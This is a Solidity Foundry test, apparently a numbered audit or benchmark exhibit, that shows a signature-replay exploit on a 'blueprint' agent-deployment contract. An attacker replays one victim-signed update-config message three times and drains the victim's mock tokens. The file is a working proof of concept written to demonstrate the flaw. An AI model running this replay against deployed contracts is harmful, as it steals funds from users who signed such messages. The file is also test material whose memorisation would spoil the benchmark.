// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_102_L01_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayments();
        _fundVictim(victim);

        // Victim creates an agent with token: deployment request owned by victim, status Pickup.
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", workerAddress, "serverURL", address(mockToken)
        );

        // Victim signs a gasless update-config message.
        string memory updatedConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the captured signature repeatedly.
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, updatedConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, updatedConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, updatedConfig, sig);
        vm.stopPrank();

        // Victim paid create cost plus three replay charges.
        assertEq(mockToken.balanceOf(victim), 1000e18 - COST - 3 * COST, "victim drained by signature replay");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
